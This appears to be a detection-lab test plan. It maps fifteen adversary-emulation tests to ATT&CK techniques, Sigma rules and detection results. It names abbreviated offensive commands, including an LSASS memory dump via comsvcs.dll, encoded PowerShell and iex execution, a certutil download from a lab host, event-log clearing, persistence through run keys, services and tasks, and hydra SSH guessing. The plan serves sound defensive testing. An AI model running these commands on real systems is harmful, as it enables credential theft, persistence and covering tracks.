# Adversary Emulation Test Plan

14 ATT&CK techniques, 15 tests. Windows tests run with Invoke-AtomicRedTeam (`scripts/attack/06-run-atomics.ps1`); network tests run from Kali (`scripts/attack/kali-attacks.sh`). Every run is logged with UTC start/end times so telemetry and alerts can be matched to the test.

Tests were chosen to need **no downloaded offensive tooling**: they use built-in Windows binaries (LOLBins) or harmless Atomic helper files, so they run on an isolated network with no internet.

| # | Tactic | Technique | Test (Atomic GUID) | Host | Key telemetry expected | Planned Sigma rule | Detected | FP before | FP after |
|---|---|---|---|---|---|---|---|---|---|
| 1 | Discovery | T1082 System Information Discovery | `systeminfo` + disk enum reg query (66703791) | win-victim | Sysmon 1 / 4688 `systeminfo.exe`, `reg.exe query` | `win_recon_systeminfo.yml` | Yes (Custom 100100) | 0 | 0 |
| 2 | Discovery | T1087.001 Local Account Discovery | `net user`, `net localgroup`, `cmdkey /list` (80887bec) | win-victim | Sysmon 1 `net.exe`/`net1.exe`, `cmdkey.exe` | `win_recon_local_accounts.yml` | Yes (Built-in 92031) | 8 | 4 |
| 3 | Execution | T1059.001 PowerShell | `powershell.exe -e <base64>` (a538de64) | win-victim | Sysmon 1 `-e`/`-enc` flag; 4104 decoded script block | `win_powershell_encoded_cmd.yml` | Yes (Built-in 92057) | 0 | 0 |
| 4 | Execution | T1059.001 PowerShell | Base64 script stored in HKCU, run with `iex` (fa050f5e) | win-victim | Sysmon 13 `HKCU\Software\Classes\AtomicRedTeam`; 4104 `FromBase64String` + `iex` | `win_powershell_iex_base64.yml` | Yes (Built-in 91809/92041) | 0 | 0 |
| 5 | Persistence | T1053.005 Scheduled Task | `schtasks /create /tn spawn` (42f53695) | win-victim | 4698; Sysmon 1 `schtasks.exe /create`; TaskScheduler 106 | `win_schtasks_create.yml` | Yes (Built-in 60228) | 0 | 0 |
| 6 | Persistence | T1547.001 Registry Run Keys | `reg add ...\CurrentVersion\Run` (e55be3fd) | win-victim | Sysmon 13 `TargetObject` under `\CurrentVersion\Run\` | `win_registry_run_key.yml` | Yes (Built-in 92302) | 0 | 0 |
| 7 | Persistence | T1543.003 Windows Service | `sc.exe create AtomicTestService_CMD` (981e2942) | win-victim | System 7045; Sysmon 1 `sc.exe create`; Sysmon 13 Services key | `win_service_install_sc.yml` | Yes (Built-in 61138/92307) | 0 | 0 |
| 8 | Persistence | T1136.001 Local Account | `net user /add` (6657864e) | win-victim | 4720; Sysmon 1 `net.exe user /add` | `win_local_user_created.yml` | Yes (Built-in 92040/60109) | 0 | 0 |
| 9 | Credential Access | T1003.001 LSASS Memory | `rundll32 comsvcs.dll, MiniDump` (2536dee2) | win-victim | Sysmon 10 `TargetImage lsass.exe`; Sysmon 1 `comsvcs.dll` + `MiniDump`; Sysmon 11 `.dmp` | `win_lsass_dump_comsvcs.yml`, `win_lsass_access_suspicious.yml` | Yes (Custom 100101) | 0 | 0 |
| 10 | Defense Evasion | T1218.011 Rundll32 | `rundll32 vbscript:...RunHTMLApplication` (638730e7) | win-victim | Sysmon 1 rundll32 cmdline `vbscript:` / `RunHTMLApplication` | `win_rundll32_script_protocol.yml` | Yes (Custom 100102) | 0 | 0 |
| 11 | Defense Evasion | T1218.005 Mshta | `mshta vbscript:Execute(...)` -> PowerShell (906865c3) | win-victim | Sysmon 1 `mshta.exe` cmdline `vbscript:`; child `powershell.exe` | `win_mshta_inline_script.yml` | Yes (Custom 100103) | 0 | 0 |
| 12 | Command and Control | T1105 Ingress Tool Transfer | `certutil -urlcache -f http://10.10.10.66:8000/...` (dd3b61dd) | win-victim + sensor | Sysmon 1 `certutil -urlcache`; Sysmon 3 to Kali:8000; Zeek http.log; Suricata alert | `win_certutil_download.yml` | Yes (Custom 100104) | 0 | 0 |
| 13 | Defense Evasion | T1070.001 Clear Windows Event Logs | `wevtutil cl Security` (custom) | win-victim | Security 1102; Sysmon 1 `wevtutil.exe cl` | `win_eventlog_cleared.yml` | Yes (Built-in 63103) | 0 | 0 |
| 14 | Discovery | T1046 Network Service Discovery | `nmap -sS -sV -p 1-1024` | kali -> win/sensor | Suricata ET SCAN alerts; Zeek conn.log many REJ/S0 | `net_portscan_zeek.yml` | Yes (Custom 100111) | 0 | 0 |
| 15 | Credential Access | T1110.001 Password Guessing | `hydra` 50 attempts vs SSH | kali -> sensor | Wazuh sshd rules (5710/5760/5712), Zeek ssh.log | `linux_ssh_bruteforce.yml` | Yes (Built-in 5763/5712) | 0 | 0 |

**Memory forensics:** right after test 9 the runner pauses so a VMware snapshot (with RAM) can be taken. The `.vmem` file is analysed with Volatility 3 for incident report #3.

**Results:** run 1 (built-in rules only) 9/15 detected; run 2 with custom rules 15/15. See `results/run1-analysis.md` and `results/run2-scorecard.md`.

**False positives:** benign 24 h baseline, see `results/baseline-24h-fp.md`.

**Metrics**: detection rate = tests with at least one alert / 15; false positives counted over a 24 h baseline window of normal VM use, before and after tuning.
